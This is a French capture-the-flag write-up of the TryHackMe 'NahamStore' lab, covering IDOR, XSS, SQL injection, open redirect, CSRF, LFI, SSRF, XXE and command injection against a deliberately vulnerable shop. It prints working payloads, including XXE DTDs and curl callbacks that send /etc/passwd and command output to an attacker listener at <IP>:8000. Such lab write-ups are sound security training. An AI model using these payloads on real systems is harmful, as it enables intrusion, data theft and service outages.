# NahamStore — TryHackMe — Write-up

> Boutique e-commerce volontairement vulnérable (basée sur le contenu de NahamSec).
> L'objectif : identifier et exploiter un large éventail de vulnérabilités web réalistes.
>
> *Les flags et toute donnée personnelle (PII, SSN, cartes bancaires, noms, adresses) ont été volontairement retirés de ce write-up.*

## Sommaire

- [Reconnaissance](#reconnaissance)
- [Architecture découverte](#architecture-découverte)
- [1. IDOR](#1-idor-insecure-direct-object-reference)
- [2. Cross-Site Scripting (XSS)](#2-cross-site-scripting-xss)
- [3. Injection SQL](#3-injection-sql)
- [4. Open Redirect](#4-open-redirect)
- [5. CSRF](#5-cross-site-request-forgery-csrf)
- [6. LFI](#6-local-file-inclusion-lfi)
- [7. SSRF](#7-ssrf)
- [8. XXE (×2)](#8-xxe-xml-external-entity-×2)
- [9. RCE — injection PHP](#9-rce--injection-de-code-php)
- [10. Blind RCE — injection de commande](#10-blind-rce--injection-de-commande-princexml)
- [Enseignements](#enseignements)

---

## Reconnaissance

### Énumération de sous-domaines

Le domaine public réel (`nahamstore.com`) a servi de point de départ pour le passif :

```bash
subfinder -d nahamstore.com        # → révèle "nahamstore-2020"
```

Puis brute-force de vhosts sur la cible. La page par défaut recopie l'en-tête `Host`,
ce qui rend le filtre par taille (`-fs`) inutilisable → filtrer par nombre de mots :

```bash
ffuf -u http://nahamstore.thm/ -H "Host: FUZZ.nahamstore.thm" \
     -w wordlist.txt -fw 125
```

Sous-domaines obtenus : `www`, `shop`, `marketing`, `stock`,
`nahamstore-2020`, `nahamstore-2020-dev`.

### Ports

Au-delà du port 80, un service additionnel écoute sur le **port 8000**
(un panneau d'administration « Marketing Manager », voir §9).

---

## Architecture découverte

L'application est un ensemble de **conteneurs Docker** derrière un reverse proxy, avec un
MVC PHP maison (`Autoload.php`, `Route.php`, `Output.php`, `View.php`, `controllers/`, `models/`),
PHP 7.4-fpm et nginx. Au moins **cinq services internes distincts** ont été identifiés
(chacun avec son propre système de fichiers) :

| Rôle | Exposition |
|------|------------|
| Application principale | `nahamstore.thm:80` |
| API stock | `stock.nahamstore.thm` |
| Marketing Manager | `nahamstore.thm:8000` + `marketing.nahamstore.thm` |
| Générateur de PDF (PrinceXML) | interne |
| **API interne** (`internal-api.nahamstore.com`) | **non exposée** — accessible uniquement via SSRF |

---

## 1. IDOR (Insecure Direct Object Reference)

### 1.a — API clients de développement (non authentifiée)

- **Endpoint** : `GET http://nahamstore-2020-dev.nahamstore.thm/api/customers/?customer_id=<ID>`
- **Impact** : fuite de PII complètes (nom, email, téléphone, **SSN**) en incrémentant simplement l'ID.
- **Découverte** : énumération du sous-domaine `-dev` → content discovery → `/api/customers/`.

### 1.b — IDOR par injection de paramètre dans le générateur PDF

- **Endpoint** : `POST /pdf-generator` avec `what=order&id=<ID>`
- `id=7` seul → *« Order does not belong to this user_id »*.
- Le message d'erreur **révèle le nom du paramètre interne** (`user_id`). Le serveur construit
  en interne une requête du type `...?id=7&user_id=<session>`. En injectant un second paramètre :

  ```
  id=7%26user_id%3D5      →  id=7&user_id=5
  ```

  le `user_id` attaquant est pris en compte → **reçu PDF de la commande d'un autre utilisateur**.

### 1.c — Adresses, retours

| Requête | Faille |
|---|---|
| `POST /basket` `address_id=<ID>` | affiche l'adresse de n'importe quel client |
| `GET /returns/<ID>?auth=<md5(ID)>` | le jeton `auth` est un simple `md5(ID)` **calculable** |

> **Leçon** : un message d'erreur trop bavard (« does not belong to this *user_id* ») est en soi
> une fuite — il livre le nom exact du paramètre à injecter.

---

## 2. Cross-Site Scripting (XSS)

Cinq XSS distinctes, couvrant la plupart des contextes d'injection.

| # | Endpoint | Paramètre | Contexte | Clé de l'exploitation |
|---|----------|-----------|----------|------------------------|
| 2.a | `POST /returns` | `return_info` | dans un `<textarea>` | fermer `</textarea>` ; **reflet après un 302** (⇒ Dalfox `-F`) |
| 2.b | `GET /search?q=` | `q` | chaîne JS `'...'` | `<>` encodés mais **`'` non échappée** : `';alert(1)//` |
| 2.c | page 404 | chemin / n'importe quel paramètre | HTML | REQUEST_URI reflétée **sans aucun encodage** |
| 2.d | `GET /product?id=…&name=` | `name` | dans `<title>` (RCDATA) | fermer `</title>` d'abord |
| 2.e | `GET /product?id=1&discount=` | `discount` (caché, normalement POST) | attribut `value="…"` | `<>'` filtrés mais **`"` passe** → sortir de l'attribut : `" onfocus=alert(1) autofocus x="` |
| 2.f | `GET http://marketing.nahamstore.thm/?error=` | `error` (caché) | HTML | trouvé par fuzzing de noms de paramètres |

### XSS stockée — via en-tête HTTP

- **Injection** : en-tête **`User-Agent`** au moment de la validation de commande (`POST /basket`).
- **Rendu** : `GET /account/orders/<ID>` → `User Agent: <strong>INJECTION</strong>`, **sans encodage**.
- **Méthode de découverte** : commande passée avec un marqueur unique par en-tête potentiel
  (`User-Agent`, `Referer`, `X-Forwarded-For`, …) → seul `User-Agent` ressort dans la page.
- **Impact** : la charge s'exécute dans le navigateur de **quiconque consulte la commande**
  (typiquement un opérateur / admin qui traite les commandes).

> **Astuce méthodo** : pour trouver le bon paramètre caché quand la page renvoie une taille
> identique même avec un paramètre inventé, filtrer sur le **nombre de mots** et non la taille,
> ou utiliser l'auto-calibration.

---

## 3. Injection SQL

### 3.a — Error-based + UNION (page produit)

- **Endpoint** : `GET /product?id=<INJECTION>` — injection **numérique** (`LIMIT 1` final).
- **Preuve** : `?id=1'` → erreur de syntaxe MySQL.
- **UNION** : 5 colonnes, la colonne 2 (`<h1>`) sert de point d'affichage :

  ```sql
  /product?id=0 UNION SELECT 1,concat(0x5b5b,version(),0x5d5d),3,4,5-- -
  ```
- **Fingerprint** : MySQL 8.0.23, utilisateur `nahamstore_sqli1@%`, base `nahamstore`.

### 3.b — Blind, basée sur le temps (formulaire de retour)

- **Endpoint** : `POST /returns`, paramètre `order_number` — numérique, **aveugle**
  (le retour est créé quelle que soit la condition, aucune erreur affichée).
- **Détection** : `1 AND SLEEP(3)-- -` → +3 s ; `1 AND SLEEP(0)` → instantané.
- **Oracle** : `1 AND IF(<condition>,SLEEP(1.5),0)-- -`, extraction par recherche binaire sur
  `ASCII(SUBSTRING(...))`.
- Détail notable : les deux SQLi exposent des **tables différentes** → utilisateurs MySQL distincts
  avec des privilèges différents.

```bash
sqlmap -u http://nahamstore.thm/returns \
  --data="order_number=1&return_reason=1&return_info=x" \
  -p order_number --technique=T --cookie="session=..." --batch
```

---

## 4. Open Redirect

Trois paramètres acceptent un domaine externe **sans aucune validation** :

| Endpoint | Paramètre | Déclencheur |
|----------|-----------|-------------|
| `GET /?r=<URL>` | `r` (caché) | immédiat, sans authentification |
| `/login?redirect_url=<URL>` | `redirect_url` | après login réussi |
| `/account/addressbook?redirect_url=<URL>` | `redirect_url` | après ajout d'adresse |

Le plus exploitable est `r` (un simple lien suffit). `redirect_url` sur `/login` constitue un
scénario de **phishing** classique (la victime se connecte sur le vrai site puis est redirigée).

---

## 5. Cross-Site Request Forgery (CSRF)

| Formulaire | Protection | Verdict |
|------------|-----------|---------|
| `POST /account/settings/password` | **aucun jeton** | CSRF confirmée → changement de mot de passe |
| `POST /account/settings/email` | jeton `csrf_protect` | **contournable** : le serveur ne vérifie le jeton **que s'il est présent** → il suffit de **supprimer le champ**. Le jeton d'un autre utilisateur est aussi accepté. |
| `POST /account/settings/disable` | `csrf_disable_protect` | **prévisible** : simple `base64(user_id)`, pas un secret |

- **Structure du jeton `csrf_protect`** : `base64({"data": base64({"user_id":…,"timestamp":…}), "signature": md5(...)})`.
- **Impact** : prise de contrôle de compte (mot de passe ou email → « mot de passe oublié »).

```html
<!-- PoC : victime authentifiée visitant une page attaquant -->
<form action="http://nahamstore.thm/account/settings/password" method="POST">
  <input name="change_password" value="hacked123">
</form>
<script>document.forms[0].submit()</script>
```

---

## 6. Local File Inclusion (LFI)

- **Endpoint** : `GET /product/picture/?file=<FICHIER>` (sert normalement les images produit).
- **Filtre 1** : `../` supprimé **une seule fois** (non récursif) → contournement par `....//`
  (après suppression du `../` médian, il reste `../`).
- **Filtre 2** : contrôle de permission (liste blanche de chemins probable) — certains fichiers
  système sont refusés. Deux messages d'erreur distincts (« File does not exist » vs
  « …not have permission… ») forment un **oracle d'existence de fichier**.
- **Preuve** (lecture d'un fichier hors du dossier images) :

  ```
  /product/picture/?file=....//....//....//....//....//....//lfi/flag.txt
  ```

---

## 7. SSRF

### Point d'injection

- **Endpoint** : `POST /stockcheck` avec `product_id=1&server=stock.nahamstore.thm`
  (requête émise par le JS du bouton « Check Stock »).
- **Comportement** : le serveur appelle `http://<server>/product/<product_id>` et **relaie la réponse**.
- **Filtre** : `server` doit **commencer par** `stock.nahamstore.thm`.
- **Contournement** (syntaxe *userinfo* + fragment) :

  ```
  server=stock.nahamstore.thm@<HOST:PORT><PATH>%23
  ```

  Tout ce qui précède `@` est interprété comme des identifiants ; le `%23` (`#`) tronque le
  `/product/<id>` ajouté par le serveur. → **contrôle total de host + port + chemin**, la réponse
  étant relayée : un véritable proxy HTTP interne.

### Exploitation : cartographie du réseau interne

En balayant `172.17.0.0/24:80` via la SSRF (puis en lisant la racine de chaque hôte), on
reconstitue le réseau Docker :

| Hôte | Service |
|------|---------|
| `172.17.0.1` / `.2` | application principale |
| `172.17.0.3` | API stock |
| `172.17.0.4` | Marketing Manager |
| `172.17.0.5` | service tiers |
| **`172.17.0.6`** | **`internal-api.nahamstore.com`** — **non exposée publiquement** |

### Ouverture majeure : API interne

Le service `172.17.0.6` n'a **aucune route publique**. Via la SSRF (en injectant le chemin
dans `server` avant le `#`) :

- `GET /orders` → liste des commandes (identifiants hashés)
- `GET /orders/<hash>` → **données clients complètes + informations de paiement**

> ⚠️ **Piège opérationnel** : scanner via SSRF un **sous-réseau inexistant** fait pendouiller
> les requêtes côté serveur (pas de timeout court) et **sature le pool PHP-FPM** → l'application
> tombe plusieurs minutes. **Se limiter aux hôtes réels et y aller doucement.**

---

## 8. XXE (XML External Entity) ×2

### 8.a — XXE aveugle (OOB) via upload de feuille de temps

- **Endpoint** : `POST /staff` (authentifié), champ fichier `timesheet` « xlsx only ».
- **Vecteur** : un `.xlsx` est une **archive ZIP de fichiers XML**. Le serveur parse
  `xl/workbook.xml` / `xl/worksheets/sheet1.xml` avec les entités externes activées.
- **Aveugle** : la réponse ne reflète jamais le contenu → **exfiltration out-of-band** obligatoire
  (le serveur rappelle un listener attaquant).

```xml
<!-- dans xl/workbook.xml -->
<!DOCTYPE workbook [<!ENTITY % remote SYSTEM "http://<IP>:8000/evil.dtd">%remote;]>
```

```dtd
<!-- evil.dtd : exfil base64 (car un fichier multi-lignes casserait l'URL) -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<IP>:8000/leak?d=%file;'>">
%eval;%exfil;
```

Lecture de fichiers arbitraires (en changeant la ressource dans `evil.dtd`) : confirmation d'un
conteneur Docker, de la config nginx (`root /var/www/html/public`), de la structure MVC, etc.
Pour les gros fichiers (> ~6 Ko), utiliser `php://filter/zlib.deflate/convert.base64-encode`
puis décompresser localement.

### 8.b — XXE in-band (réfléchie) sur l'API stock

- **Endpoint** : `POST http://stock.nahamstore.thm/product/<id>?xml`
- **Déclencheur clé** : le paramètre de query **`?xml`** fait basculer l'endpoint en mode parsing XML :
  il lit alors le `X-Token` depuis le **corps XML** au lieu de l'en-tête. Le corps est donc **parsé
  avant la validation du token**. Sans `?xml`, le token (en-tête) est validé en premier et le corps
  n'est jamais analysé.
- **In-band** : la valeur du token est reconcaténée dans le message d'erreur
  `"X-Token <valeur> is invalid"` → le contenu du fichier est **reflété dans la réponse**.

```http
POST /product/1?xml HTTP/1.1
Host: stock.nahamstore.thm
Content-Type: application/xml; charset=utf-8
X-Token: x

<?xml version="1.0"?>
<!DOCTYPE data [ <!ELEMENT data ANY> <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<data><X-Token>&xxe;</X-Token></data>
```

> **Leçon** : quand une validation bloque (ici le token), ne pas s'acharner à la *satisfaire* —
> tester les **variantes d'entrée qui changent le comportement du parseur** (paramètre de query,
> `Content-Type`, extension, méthode). Le `?xml` était tout le secret.

---

## 9. RCE — injection de code PHP

### Surface : panneau « Marketing Manager » (port 8000)

- Révélé par `robots.txt` → `Disallow: /admin`.
- `/admin/login` : formulaire username/password, **sans CSRF**.
- **Identifiants par défaut `admin:admin`** fonctionnent.

> **Leçon** : un identifiant « évident » comme `admin:admin` doit toujours être **retesté à la main** —
> un brute-force scripté peut le rater à cause d'un détail de session/première requête.

### Vecteur

Le tableau de bord liste des campagnes (`/admin/<md5>`). Chaque campagne possède un champ
**`code`** (textarea) contenant le **template HTML** de sa landing page. Ce template est
**exécuté comme du PHP** lors du rendu public sur `http://marketing.nahamstore.thm/<md5>`.

```php
# Sonde multi-moteur dans le champ `code` :
#   <?php echo 7*7; ?>  → 49        (exécuté)
#   {{7*7}} ${7*7} {7*7} → verbatim  (non interprétés)
# ⇒ PHP pur, pas un moteur de template.

<?php system('id'); ?>
```

Puis visiter la page publique de la campagne → la sortie de la commande est reflétée.
Exécution en tant que `www-data`.

> Toujours **restaurer** le `code` original de la campagne après le test.

---

## 10. Blind RCE — injection de commande (PrinceXML)

### Identification du moteur

Les métadonnées d'un PDF généré légitimement indiquent `Producer (Prince 14 ...)` →
**PrinceXML**, invoqué en ligne de commande côté serveur. C'est ce détail qui oriente vers une
**injection de commande** plutôt qu'un SSTI.

> **Leçon** : identifier le moteur **avant** de choisir la technique. Les métadonnées
> (`Producer` / `Creator`) d'un PDF sont un indice précieux.

### Exploitation

- **Endpoint** : `POST /pdf-generator` (`what=order&id=<ID>`) — le même que l'IDOR §1.b.
- Le paramètre `id` est inséré dans la commande shell `prince …` dans un contexte **entre
  guillemets doubles** : seules les **substitutions** s'exécutent (`$( )` et backticks ;
  `;` `|` `%0a` ne passent pas). C'est le pattern du callback OOB qui le révèle.
- **Aveugle** : la réponse est un PDF → exfiltration out-of-band.

```bash
# Détection
id=5$(curl http://<IP>:8000/x)        # ou  id=5`curl http://<IP>:8000/x`

# Exfiltration de la sortie d'une commande (base64 dans le chemin du callback)
what=order&id=5$(curl -s http://<IP>:8000/TAG-$(id | base64 -w0))
```

Exécution confirmée en tant que `www-data` sur un conteneur dédié au PDF.

> **Leçon** : pour une blind RCE, la sonde **multi-payload + callback OOB** répond à deux
> questions d'un coup — *est-ce vulnérable ?* et *quel contexte shell ?* (le fait que seules
> les substitutions passent trahit les guillemets doubles).

---

## Enseignements

- **Lire les messages d'erreur** : « does not belong to this *user_id* » a directement livré le
  paramètre à injecter (IDOR § 1.b).
- **Le contexte dicte le payload** (XSS) : `<textarea>`, chaîne JS, attribut, `<title>`… chacun
  demande une évasion différente, et les filtres partiels (`<>` retirés mais `"` conservé) laissent
  souvent une porte.
- **Identifier la techno avant d'attaquer** : xlsx = ZIP de XML (XXE), `Producer: Prince` (injection
  de commande), sonde `7*7` pour distinguer SSTI / PHP.
- **Face à un contrôle, chercher à le contourner autrement qu'en le satisfaisant** : `?xml` pour
  l'XXE stock, userinfo `@` + `#` pour la SSRF, `....//` pour la LFI.
- **Prudence sur la SSRF** : un scan de réseau trop large peut **faire tomber la cible** en saturant
  le pool de workers — rester sur les hôtes réels.
- **Tester les « évidences » à la main** : `admin:admin` fonctionnait là où un script l'avait manqué.

---

*Write-up à vocation pédagogique, réalisé dans le cadre légal de la plateforme TryHackMe.*
